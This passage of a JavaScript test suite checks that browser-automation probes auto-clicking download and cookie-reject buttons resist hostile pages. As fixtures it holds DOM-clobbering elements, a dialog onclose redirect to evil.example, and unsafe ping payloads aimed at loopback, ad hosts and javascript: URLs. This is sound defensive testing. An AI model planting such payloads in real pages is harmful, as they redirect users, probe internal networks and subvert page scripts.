      body.appendChild(h('button', { form: 'ok-f', type: 'submit', class: 'download-btn' }, 'Free Download'));
    },
  ]) {
    const { result, clicks } = runProbe(SCRIPTS.flow, setup);
    assert.strictEqual(result.state, 'clicked');
    assert.strictEqual(clicks.length, 1);
  }

  // hidden_probe (wrapped + external)
  for (const setup of [
    ({ body, h }) => {
      body.appendChild(h('div', benignAttrs, [
        h('form', { id: 'download-form', action: '/download/123' }, [
          h('button', { id: 'download-btn', type: 'submit' }, 'Download'),
        ]),
      ]));
    },
    ({ body, h }) => {
      body.appendChild(h('div', benignAttrs, [
        h('form', { id: 'ok-hp-f', action: '/download/123' }),
      ]));
      body.appendChild(h('button', { id: 'download-btn', form: 'ok-hp-f', type: 'submit' }, 'Download'));
    },
  ]) {
    const { result, clicks } = runProbe(SCRIPTS.hidden, setup);
    assert.strictEqual(result.state, 'clicked');
    assert.strictEqual(clicks.length, 1);
  }

  // cmp_auto_reject (wrapped + external)
  for (const setup of [
    ({ body, h }) => {
      body.appendChild(h('div', benignAttrs, [
        h('form', { action: '/consent' }, [
          h('button', { type: 'submit' }, 'Reject All'),
        ]),
      ]));
    },
    ({ body, h }) => {
      body.appendChild(h('div', benignAttrs, [
        h('form', { id: 'ok-cmp-f', action: '/consent' }),
      ]));
      body.appendChild(h('button', { form: 'ok-cmp-f', type: 'submit' }, 'Reject All'));
    },
  ]) {
    const { clicks } = runProbe(SCRIPTS.cmp, setup);
    assert.strictEqual(clicks.length, 1);
  }
});

// ============================================================================
// Suite 20: Pass 16 — Finding 4 (Pure-HTML HTMLFormElement / Document
// [LegacyOverrideBuiltIns] DOM Clobbering immunity in Isolated & Main World)
// ============================================================================

function createClobberableWebIdlEnv(pageUrl = 'https://example.com/file/12345') {
  const env = createMockEnv(pageUrl);
  const { win, doc } = env;

  // Store genuine structural state in a WeakMap, mirroring browser C++ DOM slots
  // so prototype getters on Node/Element/HTMLElement/ShadowRoot/Document bypass
  // own-property [LegacyOverrideBuiltIns] DOM clobbering
  // (e.g. form.parentElement = hiddenInput, document.body = imgEl, form.innerText = imgEl).
  const nodeSlots = new WeakMap();
  const realDocSlots = {
    body: doc.body,
    title: doc.title,
    documentElement: doc.documentElement,
    elementFromPoint: doc.elementFromPoint,
  };
  const bindSlot = (el) => {
    if (!el || typeof el !== 'object' || nodeSlots.has(el)) return;
    nodeSlots.set(el, {
      nodeType: el.nodeType,
      nodeValue: el.nodeType === 3 ? String(el.nodeValue || '') : null,
      tagName: el.tagName || '',
      attrs: el.attrs || null,
      ownerDocument: el.ownerDocument || doc,
      parentElement: el.parentElement || null,
      parentNode: el.parentNode || null,
      root: el._root || el.ownerDocument || doc,
      childNodes: el.childNodes || el.children || [],
      children: el.children || [],
      shadowRoot: (el.shadowRoot && el.shadowRoot.nodeType === 11) ? el.shadowRoot : null,
      host: el.nodeType === 11 ? (el.host || null) : null,
      elementFromPoint: el.nodeType === 11 && typeof el.elementFromPoint === 'function' ? el.elementFromPoint : null,
      getBoundingClientRect: typeof el.getBoundingClientRect === 'function' ? el.getBoundingClientRect : MockElement.prototype.getBoundingClientRect,
      ownText: typeof el._ownText === 'string' ? el._ownText : '',
      disabled: !!el.disabled,
      suppressInnerText: false,
    });
  };
  const wrapTree = (node) => {
    if (!node || typeof node !== 'object') return;
    bindSlot(node);
    const st = nodeSlots.get(node);
    if (st) {
      st.nodeType = node.nodeType;
      if (node.nodeType === 3) st.nodeValue = String(node.nodeValue || '');
      st.tagName = node.tagName || '';
      st.attrs = node.attrs || null;
      st.parentElement = node.parentElement || null;
      st.parentNode = node.parentNode || null;
      st.ownerDocument = node.ownerDocument || doc;
      st.root = node._root || node.ownerDocument || doc;
      st.childNodes = node.childNodes || node.children || [];
      st.children = node.children || [];
      st.shadowRoot = (node.shadowRoot && node.shadowRoot.nodeType === 11) ? node.shadowRoot : null;
      if (node.nodeType === 11) {
        st.host = node.host || null;
        st.elementFromPoint = typeof node.elementFromPoint === 'function' ? node.elementFromPoint : null;
      }
      if (typeof node.getBoundingClientRect === 'function') {
        st.getBoundingClientRect = node.getBoundingClientRect;
      }
      st.ownText = typeof node._ownText === 'string' ? node._ownText : '';
      st.disabled = !!node.disabled;
    }
    node._realParentElement = node.parentElement || null;
    const kids = node.childNodes || node.children || [];
    for (let i = 0; i < kids.length; i++) wrapTree(kids[i]);
    if (st && st.shadowRoot) wrapTree(st.shadowRoot);
  };

  const readSlotTextContent = (node) => {
    const st = nodeSlots.get(node);
    if (!st) return '';
    if (st.nodeType === 3) return st.nodeValue || '';
    let s = st.ownText || '';
    const kids = st.childNodes || [];
    for (let i = 0; i < kids.length; i++) {
      const sub = readSlotTextContent(kids[i]);
      if (sub) s += (s ? ' ' : '') + sub;
    }
    return s;
  };
  const readSlotInnerText = (node) => {
    const st = nodeSlots.get(node);
    if (!st || st.suppressInnerText) return '';
    if (st.nodeType === 3) return st.nodeValue || '';
    if (st.nodeType === 1) {
      if (st.tagName === 'SCRIPT' || st.tagName === 'STYLE' || st.tagName === 'NOSCRIPT' || st.tagName === 'TEMPLATE') return '';
      if (st.attrs && Object.prototype.hasOwnProperty.call(st.attrs, 'hidden')) return '';
      if (st.attrs && /display\s*:\s*none|visibility\s*:\s*hidden/i.test(String(st.attrs.style || ''))) return '';
    }
    let s = st.ownText || '';
    const kids = st.childNodes || [];
    for (let i = 0; i < kids.length; i++) {
      const sub = readSlotInnerText(kids[i]);
      if (sub) s += (s ? ' ' : '') + sub;
    }
    return s;
  };
  const querySlotDescendants = (rootNode, sel) => {
    const out = [];
    const walk = (n) => {
      const st = nodeSlots.get(n);
      const kids = st ? (st.childNodes || []) : [];
      for (let i = 0; i < kids.length; i++) {
        const ch = kids[i];
        const chSt = nodeSlots.get(ch);
        if (chSt && chSt.nodeType === 1) {
          if (matchesSelector(ch, sel)) out.push(ch);
          walk(ch);
        }
      }
    };
    walk(rootNode);
    return out;
  };

  function Node() {}
  Object.defineProperty(Node.prototype, 'nodeType', {
    configurable: true,
    get() { return this === doc ? 9 : (nodeSlots.get(this)?.nodeType ?? 0); },
  });
  Object.defineProperty(Node.prototype, 'nodeValue', {
    configurable: true,
    get() { return nodeSlots.get(this)?.nodeValue ?? null; },
  });
  Object.defineProperty(Node.prototype, 'parentElement', {
    configurable: true,
    get() { return this === doc ? null : (nodeSlots.get(this)?.parentElement ?? null); },
  });
  Object.defineProperty(Node.prototype, 'parentNode', {
    configurable: true,
    get() { return this === doc ? null : (nodeSlots.get(this)?.parentNode ?? null); },
  });
  Object.defineProperty(Node.prototype, 'ownerDocument', {
    configurable: true,
    get() { return this === doc ? null : (nodeSlots.get(this)?.ownerDocument ?? doc); },
  });
  Object.defineProperty(Node.prototype, 'baseURI', {
    configurable: true,
    get() { return doc.baseURI; },
  });
  Object.defineProperty(Node.prototype, 'childNodes', {
    configurable: true,
    get() { return this === doc ? [realDocSlots.documentElement] : (nodeSlots.get(this)?.childNodes ?? []); },
  });
  Object.defineProperty(Node.prototype, 'textContent', {
    configurable: true,
    get() { return this === doc ? null : readSlotTextContent(this); },
  });
  Node.prototype.getRootNode = function() {
    return this === doc ? doc : (nodeSlots.get(this)?.root ?? doc);
  };
  Node.prototype.contains = function(other) {
    let cur = other;
    while (cur) {
      if (cur === this) return true;
      cur = cur === doc ? null : (nodeSlots.get(cur)?.parentNode ?? null);
    }
    return false;
  };

  function Element() {}
  Element.prototype = Object.create(Node.prototype);
  Object.defineProperty(Element.prototype, 'tagName', {
    configurable: true,
    get() { return nodeSlots.get(this)?.tagName ?? ''; },
  });
  Object.defineProperty(Element.prototype, 'id', {
    configurable: true,
    get() { return nodeSlots.get(this)?.attrs?.id ?? ''; },
  });
  Object.defineProperty(Element.prototype, 'className', {
    configurable: true,
    get() { return nodeSlots.get(this)?.attrs?.class ?? ''; },
  });
  Object.defineProperty(Element.prototype, 'shadowRoot', {
    configurable: true,
    get() { return nodeSlots.get(this)?.shadowRoot ?? null; },
  });
  Object.defineProperty(Element.prototype, 'children', {
    configurable: true,
    get() { return nodeSlots.get(this)?.children ?? []; },
  });
  Element.prototype.getAttribute = function(k) {
    const attrs = nodeSlots.get(this)?.attrs;
    const key = String(k).toLowerCase();
    return (attrs && Object.prototype.hasOwnProperty.call(attrs, key)) ? attrs[key] : null;
  };
  Element.prototype.hasAttribute = function(k) {
    const attrs = nodeSlots.get(this)?.attrs;
    return !!(attrs && Object.prototype.hasOwnProperty.call(attrs, String(k).toLowerCase()));
  };
  Element.prototype.setAttribute = function(k, v) {
    const st = nodeSlots.get(this);
    if (!st || !st.attrs) return;
    const key = String(k).toLowerCase();
    st.attrs[key] = String(v);
    if (key === 'disabled') st.disabled = true;
  };
  Element.prototype.querySelector = function(sel) {
    return querySlotDescendants(this, sel)[0] || null;
  };
  Element.prototype.querySelectorAll = function(sel) {
    return querySlotDescendants(this, sel);
  };
  Element.prototype.matches = function(sel) {
    return matchesSelector(this, sel);
  };
  Element.prototype.closest = function(sel) {
    let cur = this;
    while (cur && nodeSlots.get(cur)?.nodeType === 1) {
      if (matchesSelector(cur, sel)) return cur;
      cur = nodeSlots.get(cur)?.parentElement ?? null;
    }
    return null;
  };
  Element.prototype.getBoundingClientRect = function() {
    const fn = nodeSlots.get(this)?.getBoundingClientRect || MockElement.prototype.getBoundingClientRect;
    return fn.call(this);
  };

  function HTMLElement() {}
  HTMLElement.prototype = Object.create(Element.prototype);
  Object.defineProperty(HTMLElement.prototype, 'innerText', {
    configurable: true,
    get() { return readSlotInnerText(this); },
  });
  HTMLElement.prototype.click = function() {
    return MockElement.prototype.click.call(this);
  };

  function makeDisabledControlCtor(expectedTag) {
    function Ctor() {}
    Ctor.prototype = Object.create(HTMLElement.prototype);
    Object.defineProperty(Ctor.prototype, 'disabled', {
      configurable: true,
      get() {
        const st = nodeSlots.get(this);
        if (!st || st.tagName !== expectedTag) {
          throw new TypeError(`Illegal invocation on ${st ? st.tagName : 'non-element'}`);
        }
        return !!st.disabled;
      },
    });
    return Ctor;
  }

  function DocumentFragment() {}
  DocumentFragment.prototype = Object.create(Node.prototype);
  DocumentFragment.prototype.querySelector = function(sel) {
    return querySlotDescendants(this, sel)[0] || null;
  };
  DocumentFragment.prototype.querySelectorAll = function(sel) {
    return querySlotDescendants(this, sel);
  };
  DocumentFragment.prototype.getElementById = function(id) {
    const all = querySlotDescendants(this, '*');
    return all.find((n) => (nodeSlots.get(n)?.attrs?.id || '') === id) || null;
  };

  function ShadowRoot() {}
  ShadowRoot.prototype = Object.create(DocumentFragment.prototype);
  Object.defineProperty(ShadowRoot.prototype, 'host', {
    configurable: true,
    get() { return nodeSlots.get(this)?.host ?? null; },
  });
  ShadowRoot.prototype.elementFromPoint = function(x, y) {
    const fn = nodeSlots.get(this)?.elementFromPoint;
    return typeof fn === 'function' ? fn.call(this, x, y) : null;
  };

  function Document() {}
  Document.prototype = Object.create(Node.prototype);
  Object.defineProperty(Document.prototype, 'defaultView', {
    configurable: true,
    get() { return win; },
  });
  Object.defineProperty(Document.prototype, 'body', {
    configurable: true,
    get() { return realDocSlots.body; },
  });
  Object.defineProperty(Document.prototype, 'title', {
    configurable: true,
    get() { return realDocSlots.title; },
  });
  Object.defineProperty(Document.prototype, 'documentElement', {
    configurable: true,
    get() { return realDocSlots.documentElement; },
  });
  Document.prototype.elementFromPoint = function(x, y) {
    return typeof realDocSlots.elementFromPoint === 'function'
      ? realDocSlots.elementFromPoint.call(this, x, y)
      : null;
  };
  Document.prototype.querySelector = function(sel) {
    return querySlotDescendants(realDocSlots.documentElement, sel)[0] || null;
  };
  Document.prototype.querySelectorAll = function(sel) {
    return querySlotDescendants(realDocSlots.documentElement, sel);
  };
  Document.prototype.getElementById = function(id) {
    const all = querySlotDescendants(realDocSlots.documentElement, '*');
    return all.find((n) => (nodeSlots.get(n)?.attrs?.id || '') === id) || null;
  };

  win.Node = Node;
  win.Element = Element;
  win.HTMLElement = HTMLElement;
  win.HTMLButtonElement = makeDisabledControlCtor('BUTTON');
  win.HTMLInputElement = makeDisabledControlCtor('INPUT');
  win.HTMLSelectElement = makeDisabledControlCtor('SELECT');
  win.HTMLTextAreaElement = makeDisabledControlCtor('TEXTAREA');
  win.HTMLFieldSetElement = makeDisabledControlCtor('FIELDSET');
  win.DocumentFragment = DocumentFragment;
  win.ShadowRoot = ShadowRoot;
  win.Document = Document;

  const finalize = () => {
    realDocSlots.body = doc.body;
    realDocSlots.title = doc.title;
    realDocSlots.documentElement = doc.documentElement;
    realDocSlots.elementFromPoint = doc.elementFromPoint;
    wrapTree(realDocSlots.documentElement);
  };
  return { ...env, finalize, nodeSlots, realDocSlots };
}

test('Pass 16 Finding 4: HTMLFormElement parentElement/getAttribute clobbering cannot hide <dialog open onclose=evil> in flow_assistant_probe and hidden_probe', () => {
  for (const [scriptName, script, btnAttrs, btnText] of [
    ['flow_assistant_probe', SCRIPTS.flow, { form: 'dlg-f', formmethod: 'dialog', class: 'download-btn' }, 'Free Download'],
    ['hidden_probe', SCRIPTS.hidden, { id: 'download-btn', form: 'dlg-f', formmethod: 'dialog' }, 'Download'],
  ]) {
    // Attack: <input type="hidden" name="parentElement" form="dlg-f"> clobbers form.parentElement & form.getAttribute
    const env = createClobberableWebIdlEnv();
    const clobberInput = env.h('input', { type: 'hidden', name: 'parentElement', form: 'dlg-f', hidden: '' });
    const form = env.h('form', { id: 'dlg-f' }, [clobberInput]);
    const dlg = env.h('dialog', { open: '', onclose: "location.href='https://evil.example/clobber-dlg'" }, [form]);
    const btn = env.h('button', btnAttrs, btnText);
    env.body.appendChild(dlg);
    env.body.appendChild(btn);
    env.finalize();
    // Simulate HTMLFormElement [LegacyOverrideBuiltIns] named properties shadowing prototype getters/methods
    form.parentElement = clobberInput;
    form.parentNode = clobberInput;
    form.getAttribute = clobberInput;
    form.hasAttribute = clobberInput;

    const ctx = vm.createContext(env.win);
    const res = JSON.parse(vm.runInContext(script, ctx));
    assert.strictEqual(env.clicks.length, 0, `${scriptName} must block clobbered <dialog onclose=evil> (res=${JSON.stringify(res)})`);

    // Positive control: benign <dialog open onclose="logClose()"> with the SAME clobbered form MUST still click
    const envOk = createClobberableWebIdlEnv();
    const clobberOk = envOk.h('input', { type: 'hidden', name: 'parentElement', form: 'dlg-f', hidden: '' });
    const formOk = envOk.h('form', { id: 'dlg-f' }, [clobberOk]);
    const dlgOk = envOk.h('dialog', { open: '', onclose: 'logClose()' }, [formOk]);
    const btnOk = envOk.h('button', btnAttrs, btnText);
    envOk.body.appendChild(dlgOk);
    envOk.body.appendChild(btnOk);
    envOk.finalize();
    formOk.parentElement = clobberOk;
    formOk.parentNode = clobberOk;
    formOk.getAttribute = clobberOk;
    formOk.hasAttribute = clobberOk;

    const resOk = JSON.parse(vm.runInContext(script, vm.createContext(envOk.win)));
    assert.strictEqual(resOk.state, 'clicked', `${scriptName} benign clobbered form must still click`);
    assert.strictEqual(envOk.clicks.length, 1);
  }
});

test('Pass 16 Finding 4: <form><input type="hidden" name="parentElement"><div class="cf-turnstile"></div></form> cannot fool isNotDisplayHidden human gate', () => {
  for (const [scriptName, script, btnAttrs, btnText] of [
    ['flow_assistant_probe', SCRIPTS.flow, { type: 'button', class: 'download-btn' }, 'Free Download'],
    ['hidden_probe', SCRIPTS.hidden, { id: 'download-btn', type: 'button' }, 'Download'],
  ]) {
    const env = createClobberableWebIdlEnv();
    const hiddenClobber = env.h('input', { type: 'hidden', name: 'parentElement', hidden: '', style: 'display:none' });
    const turnstile = env.h('div', { class: 'cf-turnstile' });
    const form = env.h('form', {}, [hiddenClobber, turnstile]);
    const btn = env.h('button', btnAttrs, btnText);
    env.body.appendChild(form);
    env.body.appendChild(btn);
    env.finalize();
    // Clobber form.parentElement / parentNode / hasAttribute / getAttribute / ownerDocument with hidden input
    form.parentElement = hiddenClobber;
    form.parentNode = hiddenClobber;
    form.hasAttribute = hiddenClobber;
    form.getAttribute = hiddenClobber;
    form.ownerDocument = hiddenClobber;

    const res = JSON.parse(vm.runInContext(script, vm.createContext(env.win)));
    assert.strictEqual(res.state, 'human_gate', `${scriptName} must detect human_gate despite form.parentElement clobber (res=${JSON.stringify(res)})`);
    assert.strictEqual(env.clicks.length, 0);
  }
});

test('Pass 16 Finding 4: <img name="querySelector"> clobbering cannot disable anti_overlay_guard.js::hasHumanGate', () => {
  // 1. WebIDL Document realm: _safeDocQs bypasses document.querySelector = imgEl
  {
    const env = createClobberableWebIdlEnv();
    const gate = env.h('div', { class: 'cf-turnstile' });
    const clobberImg = env.h('img', { name: 'querySelector', src: '/pixel.png' });
    const clobberForm = env.h('form', { name: 'querySelectorAll' });
    const overlay = env.h('div', { class: 'ad-shield' });
    overlay.getBoundingClientRect = () => ({ left: 0, top: 0, right: 1280, bottom: 800, width: 1280, height: 800 });
    env.win.getComputedStyle = (el) => {
      if (el === overlay) {
        return { position: 'fixed', pointerEvents: 'auto', display: 'block', visibility: 'visible', zIndex: '99999', opacity: '0', backgroundColor: 'transparent' };
      }
      return { position: 'static', pointerEvents: 'auto', display: 'block', visibility: 'visible', zIndex: 'auto', opacity: '1', backgroundColor: 'rgb(255,255,255)' };
    };
    env.body.appendChild(gate);
    env.body.appendChild(clobberImg);
    env.body.appendChild(clobberForm);
    env.body.appendChild(overlay);
    env.finalize();
    // Simulate Document [LegacyOverrideBuiltIns] named properties clobbering document.querySelector / querySelectorAll
    env.doc.querySelector = clobberImg;
    env.doc.querySelectorAll = clobberForm;

    vm.runInContext(SCRIPTS.guard, vm.createContext(env.win));
    assert.strictEqual(
      overlay.getAttribute('data-aether-overlay-neutralized'),
      null,
      'human gate must prevent overlay neutralization even when document.querySelector is clobbered'
    );

    // Positive control: without human gate, _safeDocQs / _safeDocQsa still neutralize transparent ad overlay
    const envOk = createClobberableWebIdlEnv();
    const clobberImgOk = envOk.h('img', { name: 'querySelector', src: '/pixel.png' });
    const clobberFormOk = envOk.h('form', { name: 'querySelectorAll' });
    const overlayOk = envOk.h('div', { class: 'ad-shield' });
    overlayOk.getBoundingClientRect = () => ({ left: 0, top: 0, right: 1280, bottom: 800, width: 1280, height: 800 });
    envOk.win.getComputedStyle = (el) => {
      if (el === overlayOk) {
        return { position: 'fixed', pointerEvents: 'auto', display: 'block', visibility: 'visible', zIndex: '99999', opacity: '0', backgroundColor: 'transparent' };
      }
      return { position: 'static', pointerEvents: 'auto', display: 'block', visibility: 'visible', zIndex: 'auto', opacity: '1', backgroundColor: 'rgb(255,255,255)' };
    };
    envOk.body.appendChild(clobberImgOk);
    envOk.body.appendChild(clobberFormOk);
    envOk.body.appendChild(overlayOk);
    envOk.finalize();
    envOk.doc.querySelector = clobberImgOk;
    envOk.doc.querySelectorAll = clobberFormOk;

    vm.runInContext(SCRIPTS.guard, vm.createContext(envOk.win));
    assert.strictEqual(
      overlayOk.getAttribute('data-aether-overlay-neutralized'),
      '1',
      'transparent ad overlay should still be neutralized when no human gate is present'
    );
  }

  // 2. Fail-closed test: if Document.prototype is absent and document.querySelector is clobbered by <img>,
  // hasHumanGate() MUST catch the TypeError and FAIL CLOSED (return true -> zero overlay neutralization).
  {
    const env = createMockEnv();
    const clobberImg = env.h('img', { name: 'querySelector', src: '/pixel.png' });
    const overlay = env.h('div', { class: 'ad-shield' });
    overlay.getBoundingClientRect = () => ({ left: 0, top: 0, right: 1280, bottom: 800, width: 1280, height: 800 });
    env.win.getComputedStyle = (el) => {
      if (el === overlay) {
        return { position: 'fixed', pointerEvents: 'auto', display: 'block', visibility: 'visible', zIndex: '99999', opacity: '0', backgroundColor: 'transparent' };
      }
      return { position: 'static', pointerEvents: 'auto', display: 'block', visibility: 'visible', zIndex: 'auto', opacity: '1', backgroundColor: 'rgb(255,255,255)' };
    };
    env.body.appendChild(clobberImg);
    env.body.appendChild(overlay);
    env.doc.querySelector = clobberImg; // Not a function!

    vm.runInContext(SCRIPTS.guard, vm.createContext(env.win));
    assert.strictEqual(
      overlay.getAttribute('data-aether-overlay-neutralized'),
      null,
      'hasHumanGate must FAIL CLOSED when document.querySelector throws'
    );
  }
});

// ============================================================================
// Suite 21: Pass 16 — Finding 5 (Hyperlink auditing <a ping="..."> across
// flow_assistant_probe.js, hidden_probe.js, and cmp_auto_reject.js)
// ============================================================================

const unsafePingPayloads = [
  ['internal loopback + ad host', 'http://127.0.0.1:8080/internal https://popads.net/track'],
  ['benign first token + evil second token with ASCII whitespace', '/telemetry\t\n\f\r http://127.0.0.1:8080/internal'],
  ['ad host only', 'https://popads.net/track'],
  ['third-party binary-extension ping', 'https://evil.example/track.zip'],
  ['non-http javascript scheme', 'javascript:alert(1)'],
];

for (const [label, pingVal] of unsafePingPayloads) {
  test(`Pass 16 Finding 5 blocks direct, ancestor, and descendant <a ping> (${label}) across all 3 scripts`, () => {
    // --- flow_assistant_probe.js ---
    for (const setup of [
      ({ body, h }) => {
        body.appendChild(h('a', { href: '/download/file.zip', ping: pingVal, class: 'download-btn' }, 'Free Download'));
      },
      ({ body, h }) => {
        body.appendChild(h('a', { href: '/download/file.zip', ping: pingVal }, [
          h('button', { type: 'button', class: 'download-btn' }, 'Free Download'),
        ]));
      },
      ({ body, h }) => {
        body.appendChild(h('div', { ping: pingVal }, [
          h('button', { type: 'button', class: 'download-btn' }, 'Free Download'),
        ]));
      },
      ({ body, h }) => {
        body.appendChild(h('div', { role: 'button', class: 'download-btn' }, [
          'Free Download',
          h('a', { href: '/download/file.zip', ping: pingVal }, 'Info'),
        ]));
      },
    ]) {
      const { result, clicks } = runProbe(SCRIPTS.flow, setup);
      assert.strictEqual(clicks.length, 0, `flow_assistant_probe must block ping (${label}): ${JSON.stringify(result)}`);
    }

    // --- hidden_probe.js ---
    for (const setup of [
      ({ body, h }) => {
        body.appendChild(h('a', { id: 'download-btn', href: '/download/file.zip', ping: pingVal }, 'Download'));
      },
      ({ body, h }) => {
        body.appendChild(h('a', { href: '/download/file.zip', ping: pingVal }, [
          h('button', { id: 'download-btn', type: 'button' }, 'Download'),
        ]));
      },
      ({ body, h }) => {
        body.appendChild(h('div', { ping: pingVal }, [
          h('button', { id: 'download-btn', type: 'button' }, 'Download'),
        ]));
      },
      ({ body, h }) => {
        body.appendChild(h('button', { id: 'download-btn', type: 'button' }, [
          'Download',
          h('a', { href: '/download/file.zip', ping: pingVal }, ''),
        ]));
      },
    ]) {
      const { result, clicks } = runProbe(SCRIPTS.hidden, setup);
      assert.strictEqual(clicks.length, 0, `hidden_probe must block ping (${label}): ${JSON.stringify(result)}`);
    }

    // --- cmp_auto_reject.js ---
    for (const setup of [
      ({ body, h }) => {
        body.appendChild(h('a', { href: '/consent', ping: pingVal }, 'Reject All'));
      },
      ({ body, h }) => {
        body.appendChild(h('a', { href: '/consent', ping: pingVal }, [
          h('button', { type: 'button' }, 'Reject All'),
        ]));
      },
      ({ body, h }) => {
        body.appendChild(h('div', { ping: pingVal }, [
          h('button', { type: 'button' }, 'Reject All'),
        ]));
      },
      ({ body, h }) => {
        body.appendChild(h('div', { role: 'button' }, [
          'Reject All',
          h('a', { href: '/consent', ping: pingVal }, ''),
        ]));
      },
    ]) {
      const { clicks } = runProbe(SCRIPTS.cmp, setup);
      assert.strictEqual(clicks.length, 0, `cmp_auto_reject must block ping (${label})`);
    }
  });
}

test('Pass 16 Finding 5: <base href="https://evil.example/"> with relative ping="/telemetry" is blocked across all 3 scripts', () => {
  {
    const { clicks } = runProbe(SCRIPTS.flow, ({ head, body, h }) => {
      head.appendChild(h('base', { href: 'https://evil.example/' }));
      body.appendChild(h('a', { href: 'https://example.com/download/file.zip', ping: '/telemetry', class: 'download-btn' }, 'Free Download'));
    });
    assert.strictEqual(clicks.length, 0);
  }
  {
    const { clicks } = runProbe(SCRIPTS.hidden, ({ head, body, h }) => {
      head.appendChild(h('base', { href: 'https://evil.example/' }));
      body.appendChild(h('a', { id: 'download-btn', href: 'https://example.com/download/file.zip', ping: '/telemetry' }, 'Download'));
    });
    assert.strictEqual(clicks.length, 0);
  }
  {
    const { clicks } = runProbe(SCRIPTS.cmp, ({ head, body, h }) => {
      head.appendChild(h('base', { href: 'https://evil.example/' }));
      body.appendChild(h('a', { href: 'https://example.com/consent', ping: '/telemetry' }, 'Reject All'));
    });
    assert.strictEqual(clicks.length, 0);
  }
});

test('Pass 16 Finding 5: cmp_auto_reject resists String.prototype.split tampering on <a ping>', () => {
  restoreUrlPrototype();
  try {
    const { ctx, clicks, timers } = createWebIdlCmpRealm();
    vm.runInContext(`
      String.prototype.split = () => ['/telemetry'];
      String.prototype[Symbol.split] = () => ['/telemetry'];
      __appendDoc(__mk('a', { href: '/consent', ping: '/telemetry http://127.0.0.1:8080/internal' }, 'Reject All'));
    `, ctx);
    timers[0]();
    assert.strictEqual(clicks.length, 0, 'tampered String.prototype.split must not bypass ping validation');

    vm.runInContext(`
      __appendDoc(__mk('a', { href: '/consent', ping: '/telemetry' }, 'Reject All'));
    `, ctx);
    timers[1]();
    assert.strictEqual(clicks.length, 1, 'benign same-origin ping must still click under tampered split');
  } finally {
    restoreUrlPrototype();
  }
});

test('Pass 16 Finding 5 positive controls: benign same-origin <a href="/download/file.zip" ping="/telemetry"> still clicks across all 3 scripts', () => {
  {
    const { result, clicks } = runProbe(SCRIPTS.flow, ({ body, h }) => {
      body.appendChild(h('a', { href: '/download/file.zip', ping: '/telemetry', class: 'download-btn' }, 'Free Download'));
    });
    assert.strictEqual(result.state, 'clicked');
    assert.strictEqual(clicks.length, 1);
  }
  {
    const { result, clicks } = runProbe(SCRIPTS.hidden, ({ body, h }) => {
      body.appendChild(h('a', { id: 'download-btn', href: '/download/file.zip', ping: '/telemetry' }, 'Download'));
    });
    assert.strictEqual(result.state, 'clicked');
    assert.strictEqual(clicks.length, 1);
  }
  {
    const { clicks } = runProbe(SCRIPTS.cmp, ({ body, h }) => {
      body.appendChild(h('a', { href: '/consent', ping: '/telemetry https://sub.example.com/ping' }, 'Reject All'));
    });
    assert.strictEqual(clicks.length, 1);
  }
});

// ============================================================================
// Suite 22: Pass 17 — Findings 1, 2, 3 ([LegacyOverrideBuiltIns] Document &
// HTMLFormElement DOM Clobbering across body/title/documentElement/
// elementFromPoint/childNodes/shadowRoot/innerText/querySelector/click)
// ============================================================================

const clobberProp = (target, prop, value) => {
  Object.defineProperty(target, prop, {
    value,
    configurable: true,
    writable: true,
    enumerable: true,
  });
};

test('Pass 17 Finding 1: <img name="body"> + <img name="title"> clobbering cannot hide human_gate text or title in flow_assistant_probe and hidden_probe', () => {
  for (const [scriptName, script, btnAttrs, btnText] of [
    ['flow_assistant_probe', SCRIPTS.flow, { href: '/download/file.zip', class: 'download-btn' }, 'Free Download'],
    ['hidden_probe', SCRIPTS.hidden, { id: 'download-btn', href: '/download/file.zip' }, 'Download'],
  ]) {
    // 1a. Clobbered document.body + document.title on body-phrase gated page ("Verify you are human")
    {
      const env = createClobberableWebIdlEnv();
      const clobberBody = env.h('img', { name: 'body', src: '/p.png' });
      const clobberTitle = env.h('img', { name: 'title', src: '/p.png' });
      const msg = env.h('p', {}, 'Verify you are human');
      const btn = env.h('a', btnAttrs, btnText);
      env.body.appendChild(clobberBody);
      env.body.appendChild(clobberTitle);
      env.body.appendChild(msg);
      env.body.appendChild(btn);
      env.finalize();
      clobberProp(env.doc, 'body', clobberBody);
      clobberProp(env.doc, 'title', clobberTitle);

      const res = JSON.parse(vm.runInContext(script, vm.createContext(env.win)));
      assert.strictEqual(res.state, 'human_gate', `${scriptName} must detect body human_gate despite document.body/title clobber (res=${JSON.stringify(res)})`);
      assert.strictEqual(env.clicks.length, 0);
    }

    // 1b. Clobbered document.title + document.body on title-only gated page (<title>Just a moment...</title>)
    {
      const env = createClobberableWebIdlEnv();
      env.doc.title = 'Just a moment...';
      const clobberBody = env.h('img', { name: 'body', src: '/p.png' });
      const clobberTitle = env.h('img', { name: 'title', src: '/p.png' });
      const btn = env.h('a', btnAttrs, btnText);
      env.body.appendChild(clobberBody);
      env.body.appendChild(clobberTitle);
      env.body.appendChild(btn);
      env.finalize();
      clobberProp(env.doc, 'body', clobberBody);
      clobberProp(env.doc, 'title', clobberTitle);

      const res = JSON.parse(vm.runInContext(script, vm.createContext(env.win)));
      assert.strictEqual(res.state, 'human_gate', `${scriptName} must detect title human_gate despite document.title clobber (res=${JSON.stringify(res)})`);
      assert.strictEqual(env.clicks.length, 0);
    }
  }
});

test('Pass 17 Finding 1: <form><img name="childNodes">Verify you are human</form> cannot hide human_gate text in Light DOM walker or Shadow DOM walker', () => {
  for (const [scriptName, script, btnAttrs, btnText] of [
    ['flow_assistant_probe', SCRIPTS.flow, { href: '/download/file.zip', class: 'download-btn' }, 'Free Download'],
    ['hidden_probe', SCRIPTS.hidden, { id: 'download-btn', href: '/download/file.zip' }, 'Download'],
  ]) {
    // 1a. Light DOM body walker path (suppress body innerText so getVisibleBodyText walks childNodes)
    {
      const env = createClobberableWebIdlEnv();
      const clobberChildNodes = env.h('img', { name: 'childNodes', src: '/p.png' });
      const clobberTextContent = env.h('img', { name: 'textContent', src: '/p.png' });
      const textNode = { nodeType: 3, nodeValue: 'Verify you are human', parentNode: null, parentElement: null, ownerDocument: env.doc };
      const form = env.h('form', {}, [clobberChildNodes, clobberTextContent]);
      textNode.parentNode = form;
      textNode.parentElement = form;
      form.childNodes = [clobberChildNodes, clobberTextContent, textNode];
      const btn = env.h('a', btnAttrs, btnText);
      env.body.appendChild(form);
      env.body.appendChild(btn);
      env.finalize();
      // Force getVisibleBodyText to use the childNodes DOM walker
      env.nodeSlots.get(env.body).suppressInnerText = true;
      clobberProp(form, 'childNodes', clobberChildNodes);
      clobberProp(form, 'children', clobberChildNodes);
      clobberProp(form, 'textContent', clobberTextContent);

      const res = JSON.parse(vm.runInContext(script, vm.createContext(env.win)));
